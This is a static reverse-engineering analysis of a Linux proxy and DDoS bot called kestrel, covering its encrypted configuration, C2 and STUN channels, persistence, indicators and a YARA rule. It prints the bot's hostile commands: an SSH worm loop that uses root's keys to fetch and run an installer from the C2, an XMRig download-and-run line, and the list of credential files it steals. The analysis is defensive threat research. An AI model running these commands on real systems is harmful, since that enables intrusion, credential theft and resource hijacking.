# Reverse Engineering Kestrel: A Linux Proxy and DDoS Bot That Hides Its C2 Behind ChaCha20 and STUN

This note is a static analysis of a Linux bot that calls itself **kestrel**. The sample is a small, statically linked, stripped ELF for x86-64. A first pass over its strings shows persistence paths, an XMRig dropper, an SSH worm and a list of more than 1,500 proxies, but no command-and-control (C2) address. The address is there: it is encrypted with ChaCha20, and a second control channel is disguised as STUN traffic.

Everything below comes from Ghidra 12.2 (headless, scripted with PyGhidra) and a few lines of Python. The sample was never executed. Where I could not confirm something statically, I say so.

Network indicators are defanged (`[.]`).

## The sample

| Field | Value |
|---|---|
| SHA-256 | `9744fb841ebb1e18ff0c9da65f67d27861cdd78c5e96b9ee82bdf4639443c33e` |
| SHA-1 | `df8c49587684b0cc277b58332bd67f0798fa55c7` |
| MD5 | `1e6d8222f614e5eadf94811704bf104b` |
| Size | 228,168 bytes |
| Type | ELF 64-bit LSB executable, x86-64, statically linked, stripped |
| Build strings | `KESTREL-BUILD-2026-12-03-STUN-HONEY-FLEET-01`, `KESTREL-BUILD-2026-12-03-STUN-HONEY-FLEET-PAD-8192` |

The binary reads `/etc/resolv.conf`, `/etc/hosts` and `/etc/services` through its own resolver, which is typical of a static build against a small libc. Ghidra finds 384 functions, none of them named.

## What the bot does

```mermaid
flowchart TD
    S[Start] --> A[Anti-analysis: TracerPid, VM and container checks]
    A --> P[Persistence: cron, systemd, init.d, udev, hotplug, inittab, profile]
    A --> G[Guardian process: respawns the bot, feeds /dev/watchdog]
    A --> C[TCP C2: REGISTER, then encrypted commands]
    A --> U[STUN channel: UDP 3478, shell commands]
    C --> D[DDoS methods, 128 threads per attack]
    C --> X[XMRig download and start]
    C --> H[Credential harvest: SSH, AWS, kube, Azure, Docker, rclone]
    C --> R[SOCKS5 proxy with web panel, reverse tunnel to the C2]
    P --> W[SSH spreading with root keys and known_hosts]
```

## Finding `main`

The entry point passes a code address to the libc start routine:

```c
void processEntry entry(undefined8 param_1, undefined4 param_2, undefined1 param_3)
{
  FUN_01027365(&LAB_0101b90c, param_2, &param_3, FUN_010271b8, FUN_01027654, 0);
}
```

`LAB_0101b90c` is `main`, but Ghidra's analysis left it as a label instead of a function. The side effect is misleading: dozens of important functions show **zero callers**, because their only caller is code that is not part of any function. Creating a function at `0x0101b90c` gives a 5.8 KB `main` that calls 78 functions and makes the whole call graph fall into place.

```python
a = toAddr(0x0101b90c)
DisassembleCommand(a, None, True).applyTo(currentProgram, monitor)
createFunction(a, "main")
```

If a stripped static binary shows many "orphan" functions, check what the entry point hands to `__libc_start_main` before assuming they are thread routines or dead code.

## Decrypting the configuration

One function, `FUN_0101cfc4`, is called with a small integer and returns a string. It references the constant `expand 32-byte k`, which is the ChaCha20 signature. Reading the state setup gives the parameters:

- **Key**: 32 bytes at `0x01014d10`
- **Nonce**: `00 11 22 33 44 55 66 77` followed by the **string index** (little endian), so each string has its own keystream
- **Counter**: starts at 0, one per 64-byte block
- **Ciphertext pointers**: table at `0x01002480`
- **Lengths**: 16-bit table at `0x01014cd0`

Nothing needs to run to recover the strings. The decryptor, working on the file itself:

```python
import struct

KEY_VA, PTR_VA, LEN_VA, COUNT = 0x01014d10, 0x01002480, 0x01014cd0, 16
rol = lambda x, n: ((x << n) | (x >> (32 - n))) & 0xffffffff

def qr(s, a, b, c, d):
    s[a] = (s[a] + s[b]) & 0xffffffff; s[d] = rol(s[d] ^ s[a], 16)
    s[c] = (s[c] + s[d]) & 0xffffffff; s[b] = rol(s[b] ^ s[c], 12)
    s[a] = (s[a] + s[b]) & 0xffffffff; s[d] = rol(s[d] ^ s[a], 8)
    s[c] = (s[c] + s[d]) & 0xffffffff; s[b] = rol(s[b] ^ s[c], 7)

def block(key, counter, index):
    st = list(struct.unpack("<4I", b"expand 32-byte k")) + list(struct.unpack("<8I", key))
    st += [counter, 0x33221100, 0x77665544, index]
    w = st[:]
    for _ in range(10):
        qr(w, 0, 4, 8, 12); qr(w, 1, 5, 9, 13); qr(w, 2, 6, 10, 14); qr(w, 3, 7, 11, 15)
        qr(w, 0, 5, 10, 15); qr(w, 1, 6, 11, 12); qr(w, 2, 7, 8, 13); qr(w, 3, 4, 9, 14)
    return struct.pack("<16I", *[(a + b) & 0xffffffff for a, b in zip(w, st)])

def decrypt_all(data, va_to_offset):
    key = data[va_to_offset(KEY_VA):][:32]
    for i in range(COUNT):
        length, = struct.unpack_from("<H", data, va_to_offset(LEN_VA) + 2 * i)
        ptr, = struct.unpack_from("<Q", data, va_to_offset(PTR_VA) + 8 * i)
        ct = data[va_to_offset(ptr):][:length]
        ks = b"".join(block(key, c, i) for c in range((length + 63) // 64))
        yield i, bytes(a ^ b for a, b in zip(ct, ks)).decode("latin1")
```

`va_to_offset` only needs the `PT_LOAD` program headers. The result:

| Index | Value | Use |
|---|---|---|
| 0, 1, 9 | `elwqelwqele[.]duckdns[.]org` | C2 host and download host |
| 14 | `108[.]165[.]95[.]35` | Fallback C2 address, STUN server, relay target |
| 2, 3 | `vps` | Tag passed to persisted copies |
| 7 | `guardian_lock` | Abstract UNIX socket used as single-instance lock |
| 10 | `guardian_grd1` | Same, for the guardian process |
| 8, 12 | `kworker`, `kworker/u8:2` | Process names |
| 11 | `kestrel` | Default tag |
| 13 | `apex4-2026-kernel-cnc-seed-9f3a` | Seed string |
| 4, 5, 6 | `jackskid`, `murdoc`, `darkiot` | Names of other botnets |
| 15 | 1,254 characters | List of competing bots and miners (`mirai`, `gafgyt`, `kinsing`, `kdevtmpfsi`, `xmrig`, `mozi`, `condi`, ...) |

I did not trace the code that consumes entries 4 to 6, 13 and 15. A list of that kind is normally used to kill competitors, but that is an inference from its content, not something I confirmed in the decompilation.

## The main C2 channel

The host is taken from the environment variable `CNC_IP` if it is set, otherwise from the decrypted domain; when the domain does not resolve, the bot falls back to the hardcoded address. `CNC_PORT` overrides the first port. The bot then tries, in order, TCP ports **9111, 80, 443, 8443 and 993**.

After connecting it sends a registration line:

```
REGISTER linux <tag> 1 <ram MB> <disk MB> v8 0 u 0.0.0.0 0 k <host key>
```

`<tag>` is `argv[1]` (default `kestrel`, `vps` for persisted copies) and is also written to `/tmp/.kestrel.tag`. `<host key>` is a 64-bit value generated once and stored in `/tmp/.gk`.

Every message in both directions is a line of **lowercase hex**. Before encoding, the bytes are XORed with a xorshift64 keystream:

```c
state = (seq * 0x9E3779B97F4A7C15) ^ key;      // 0xdeadbeefcafebabe if zero
for each byte:
    state ^= state << 13;  state ^= state >> 7;
    out = in ^ (uint8_t)state;
    state ^= state << 17;
```

The key is the constant `0x00fc34a0468b0963` for the `REGISTER` message, and that constant XORed with the host key afterwards. `seq` appears to be a per-direction message counter. This is obfuscation, not encryption: anyone who sees the `REGISTER` line has the host key.

Commands are space-separated words:

| Command | Effect |
|---|---|
| `PING` | Answers `PONG` |
| `stop [ip\|all]` | Stops the running attacks |
| `UPDATE`, `UPGRADE` | Downloads `http://<c2>/x86_64` to `.upd`, replaces every copy of the bot and restarts |
| `TASK <url>` | Downloads the URL to `/tmp/.task` and runs `sh /tmp/.task bot-task` |
| `SHELL <id>` | Connects to the C2 on TCP 9112 and attaches a shell to the socket (`/bin/sh`, then `/system/bin/sh` as used on Android) |
| `TUNNEL <id>` | Connects to the C2 on TCP 9112 and bridges it to the local proxy on `127.0.0.1:8988` |
| `PXUSERS user:pass:expiry,...` | Replaces the list of proxy accounts (up to 64) |
| `SPEED` | Measures download speed against the C2 and answers `SPEEDR <mbit>` |
| `HARVEST` | Collects credentials and sends them as `CRED ...` lines |
| `MINE <pool> <wallet>` | Downloads and starts XMRig; a `stop` variant exists, and the binary carries a `pkill` and `rm` line for `.xm` |
| `<method> <target> <seconds> [port]` | Starts a DDoS attack |

With the environment variable `APEXX_DEBUG` set, the bot logs every received command to `/tmp/apexx.log`. That name, the `apex4-...` seed and the `v8` in the registration line suggest the code base had another name before "kestrel".

## The STUN channel

A separate thread (`FUN_01022b54`) talks UDP to `108[.]165[.]95[.]35` on port **3478** every 30 seconds. The packets are valid STUN:

- A Binding Request (type `0x0001`) with the standard magic cookie `0x2112A442` and a random transaction ID
- One attribute of type `0x0006` (USERNAME) carrying `<tag>|` XORed with the 15-byte key `kestrel2026stun`

The answer must be a Binding Success Response (`0x0101`). The bot looks for an attribute of type `0x8022` (SOFTWARE), XORs it with the same key and, unless the result starts with `NOOP`, **passes it to the shell**.

So the operator keeps a command channel even if every TCP port of the main protocol is blocked, and on the wire it looks like a client asking a STUN server for its public address. A detection idea follows from the protocol: STUN SOFTWARE attributes are printable text describing the server, while here the attribute is high-entropy bytes.

## Proxy service, panel and relays

The bot is also a commercial-style proxy node:

- A listener on TCP **8988** serves SOCKS5 with username and password, and on the same port an HTML panel titled `kestrel proxy control` with `/login`, `/stats`, `/proxies`, `/country`, `/users`, `/ping`, `/adduser` and `/removeuser`. The panel has a login lockout (`429 Too Many Requests`).
- Accounts come from the C2 through `PXUSERS`, each with an expiry time.
- `TUNNEL` makes the node reachable from the C2 side even behind NAT: the bot connects out to port 9112, sends `T` plus a 16-byte identifier, and bridges that connection to its own port 8988.
- Three more listeners, on TCP **9101, 9102 and 9103**, accept connections and relay them to `108[.]165[.]95[.]35:8081`, prefixed with a line `META <client ip> <client port>`.

The last item, together with `HONEY-FLEET` in the build string, makes me think these ports imitate some service and report who connects to them, but I could not determine which service from static analysis alone.

## DDoS

An attack command starts **128 threads** of `FUN_0101f7fc` plus one `METER` thread that reports the traffic sent. The method names found in the dispatcher:

`udmux`, `roblox`, `raknet`, `fortnite`, `discord`, `stomp`, `storm`, `dnsamp`, `udpbypass`, `tcpbypass`, `http`, `https`, `http2`, `h2c`, `tls`, `tlsplus`, `tlsplusbypass`, `httpsbypass`, `cf`, `cfbypass`, `origin`, `browser`

The layer 7 methods accept a host name and resolve it; several are aimed at game services and at sites behind CDN protection.

### The embedded proxy list

The 1,643 proxy URLs seen in the strings are not a list offered to customers. They are the pool that the HTTP floods go **through**:

- The strings sit in `.rodata` from `0x01008b1d` to `0x0101416a` (573 `http://`, 856 `socks5://`, 214 `socks4://`; 1,569 unique `ip:port` pairs)
- A table of 1,643 pointers at `0x010034f0` references them
- `FUN_01026670` picks an entry with `MOV R14, qword ptr [0x10034f0 + RCX*8]`, opens the proxy (`CONNECT %u.%u.%u.%u:%u HTTP/1.1` for HTTP proxies, a SOCKS handshake otherwise) and sends the request with a Chrome 131 user agent or an HTTP/2 preface

These are third-party open proxies. They are useful to explain traffic seen on a victim, but they are poor blocking indicators.

The full list, in the order of the pointer table, is in [samples/kestrel-embedded-proxies.txt](samples/kestrel-embedded-proxies.txt).

## Miner and credential theft

`MINE` builds this command line, with the pool and wallet supplied by the C2 (none is stored in the binary):

```sh
U=http://<c2>/xmrig_x86_64; (wget -qO .xm $U || curl -so .xm $U || busybox wget -qO .xm $U); chmod 777 .xm
setsid ./.xm -o '<pool>' -u '<wallet>' -p x -k --donate-level 1 --cpu-max-threads-hint 80 --background
```

`HARVEST` reads and sends back, for `/root`, `/home/ubuntu` and `/home/www`:

- SSH private keys (`id_rsa`, `id_ed25519`)
- `.aws/credentials`, `.aws/config` and the variables `AWS_ACCESS_KEY_ID` and `AWS_SECRET_ACCESS_KEY`
- `.kube/config`, `.azure/azureProfile.json`, `.docker/config.json`, `.config/rclone/rclone.conf`

## Spreading over SSH

A thread writes and runs a shell loop that uses what the host already trusts:

```sh
for k in /root/.ssh/id_rsa /root/.ssh/id_ed25519 /root/.ssh/id_dsa /root/.ssh/id_ecdsa; do
  for h in $(grep -oE '^[^ ,]+' /root/.ssh/known_hosts | grep -v '^|' | head -25); do
    ssh -i "$k" -o StrictHostKeyChecking=no -o BatchMode=yes root@"$h" \
      'wget -q -T 15 http://<c2>/l.sh -O /tmp/.s && sh /tmp/.s ssh-spread' &
  done
done
```

No brute force and no exploit: every host that root has logged into, with a key that still works, gets the installer. Hashed `known_hosts` entries (lines starting with `|`) are skipped, which is a good reason to keep `HashKnownHosts yes`.

The spreading thread is **not started when the sandbox check fires** (see below), so a detonation in a VM will not show it.

The bot also adds an operator key to `/root/.ssh/authorized_keys`:

```
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFs/EDd76mDd3JLxIWEY6LEblRCkY38GUU0aB7qK2m/l mac
```

Fingerprint: `SHA256:q9S5k6DQu5qHJmJ0iuO86jj8Og3Jyie9BYZNDoxf588`

## Persistence and the guardian

Persistence is written everywhere the author could think of, so it survives on servers, containers with an init system and embedded Linux (OpenWrt paths are included):

| Mechanism | Paths |
|---|---|
| Copies of the binary | `/tmp/.kestrel`, `/dev/shm/.kestrel`, `/var/tmp/.kestrelw`, `/dev/shm/.kestrelw` |
| cron | `/etc/cron.d/kestrel`, `/etc/cron.d/milkd`, `/etc/cron.d/qv3b`, `/etc/crontab`, the user crontab (`@reboot /tmp/.kestrel vps`) |
| systemd | `kestrel.service` ("Guardian"), `kestrel.timer` ("Guardian Timer", every 3 minutes), `milkd.service` ("Milkd") |
| SysV init | `/etc/init.d/kestrel`, `/etc/init.d/qv3b`, `/etc/rc<N>.d/S90kestrel`, `/etc/rc<N>.d/S90qv3b`, `/etc/rc.local`, `/etc/inittab` (`::respawn:`) |
| Device events | `/etc/udev/rules.d/99-kestrel.rules`, `/etc/hotplug.d/net/99-kestrel`, `/etc/mdev.conf` |
| Shell start-up | `/etc/profile`, `.bashrc`, `.profile`, `.bash_profile` |

Before writing, it runs `chattr -i` on its own files, and it raises the socket buffer limits with `sysctl -w net.core.rmem_max=268435456` (and `wmem_max`), which only makes sense for the flood code.

Started with `--g` (or `--kestrel`) after the tag, as in `/var/tmp/.kestrelw vps --g`, the binary becomes a **guardian** instead of a bot. Every 3 seconds it rewrites the bot copies if they were deleted, restarts the bot if its PID is gone, and writes to `/dev/watchdog` so a hardware watchdog does not reboot the device. The bot does the same for the guardian. Killing one of the two processes is not enough.

Two more details from `main`:

- If the program is started under the name `wget`, it reads the path of the real binary from a file next to it (`<path>.p`) and executes that with the original arguments. `/usr/bin/wget` is referenced by the persistence code, so the bot can sit in front of the system `wget`. I did not fully trace the replacement step.
- Lock and PID files: `/tmp/.kestrel.pid`, `/tmp/.kestrelw.pid`, `/tmp/.grd2b.lock`, `/tmp/.grd2g.lock`, `/tmp/.kestrel.alive`, `/tmp/.spread`.

## Anti-analysis

- **Process name**: `/proc/self/comm` is overwritten with one of 25 names chosen at random, such as `netifd`, `dnsmasq`, `dropbear`, `kworker/u8:2`, `systemd-resolve`, `dbus-daemon`, `crond` or `telnetd`.
- **Debugger**: reads `TracerPid` from `/proc/self/status` and scans its own code for `0xCC` breakpoint bytes.
- **Sandbox**: looks for `virtualbox`, `vmware` and `hypervisor` in DMI and `/proc/cpuinfo`, for `docker`, `kubepods`, `containerd` and `libpod` in `/proc/1/cgroup`, compares PID namespaces and matches the MAC address of every interface against the prefixes of virtual network cards (QEMU `52:54:00`, VirtualBox `08:00:27` and others). A hit sets a flag that disables SSH spreading.
- **OOM killer**: writes `-1000` to `/proc/self/oom_score_adj`.
- **Strings**: only the 16 configuration strings are encrypted. Everything else is in clear text, which is what makes the static approach so productive here.

## Indicators

**Network**

| Indicator | Role |
|---|---|
| `elwqelwqele[.]duckdns[.]org` | C2 and payload host |
| `108[.]165[.]95[.]35` | Fallback C2, STUN server (UDP 3478), relay target (TCP 8081) |
| TCP 9111, 80, 443, 8443, 993 | C2 ports tried in order |
| TCP 9112 | Reverse tunnel and reverse shell to the C2 |
| `http://<c2>/l.sh`, `/x86_64`, `/xmrig_x86_64` | Installer, bot binary, miner |
| Listening TCP 8988, 9101, 9102, 9103 | Proxy and panel, relays |

**Host**

| Indicator | Role |
|---|---|
| `/tmp/.kestrel`, `/dev/shm/.kestrel`, `/var/tmp/.kestrelw`, `/dev/shm/.kestrelw` | Bot and guardian copies |
| `/tmp/.gk`, `/tmp/.kestrel.tag`, `/tmp/.kestrel.alive` | Host key, tag, heartbeat |
| `/tmp/.xm`, `/var/tmp/.xm`, `/dev/shm/.xm` | XMRig |
| `/tmp/.upd`, `/tmp/.task`, `/tmp/.s`, `/tmp/.spd`, `/tmp/.spread` | Update, task, installer, speed test, spreading script |
| `/tmp/apexx.log` | Debug log |
| systemd units `kestrel.service`, `kestrel.timer`, `milkd.service` | Persistence |
| Abstract UNIX sockets `guardian_lock`, `guardian_grd1` | Single-instance locks |
| SSH key with comment `mac`, fingerprint above | Operator access |

**YARA**

```yara
rule Linux_Kestrel_ProxyBot
{
    meta:
        description = "Kestrel Linux proxy/DDoS bot"
        sha256 = "9744fb841ebb1e18ff0c9da65f67d27861cdd78c5e96b9ee82bdf4639443c33e"
    strings:
        $build = "KESTREL-BUILD-" ascii
        $stun  = "kestrel2026stun" ascii
        $reg   = "REGISTER linux %s %d %lu %lu v8" ascii
        $panel = "kestrel proxy control" ascii
        $tag   = "/tmp/.kestrel.tag" ascii
        $key   = { 1f 8b 3c 9d 5e a7 41 6f 2b d9 0c e4 77 35 88 aa }
    condition:
        uint32(0) == 0x464c457f and 3 of them
}
```

## MITRE ATT&CK

| Technique | Where |
|---|---|
| T1027 Obfuscated Files or Information | ChaCha20 string table |
| T1036.005 Masquerading: Match Legitimate Name | Random daemon names in `/proc/self/comm` |
| T1497.001 Virtualization/Sandbox Evasion | DMI, cgroup and namespace checks |
| T1053.003 Cron, T1543.002 Systemd Service, T1037.004 RC Scripts, T1546.004 Unix Shell Configuration | Persistence |
| T1098.004 SSH Authorized Keys | Operator key |
| T1021.004 Remote Services: SSH | Spreading with stolen keys |
| T1552.001 Credentials In Files, T1552.004 Private Keys | `HARVEST` |
| T1071.001 Web Protocols, T1001.003 Protocol Impersonation | Hex line protocol on 80/443, STUN channel |
| T1090 Proxy | SOCKS5 service, reverse tunnel, attacks through open proxies |
| T1496 Resource Hijacking | XMRig |
| T1498 Network Denial of Service, T1499 Endpoint Denial of Service | Attack methods |
| T1105 Ingress Tool Transfer | Update, task and miner downloads |

## Notes on the method

- **Static first.** The bot disables part of its behaviour in a VM, so a sandbox run alone would have missed the SSH worm. The decompiler does not care about the sandbox flag.
- **Fix the call graph before reading.** The missing `main` hid the structure of the whole program.
- **Decrypt offline.** Once the cipher and its parameters are identified, the configuration can be recovered from the file without running attacker code.
- **Share the functions, not only the hashes.** I exported the 384 functions to MISP as `ghidra-function` objects with [misp-ghidra](https://github.com/MISP/misp-ghidra), together with the indicators above. Domains and file hashes change with every build; the ChaCha20 routine, the STUN client and the command dispatcher will not, and a future sample that reuses them will match on function hashes even when no classic indicator does.

Limits of this analysis: it is static only, the C2 was not contacted, the payloads it serves (`l.sh`, `xmrig_x86_64`) were not retrieved, and the items marked as not traced above remain open.
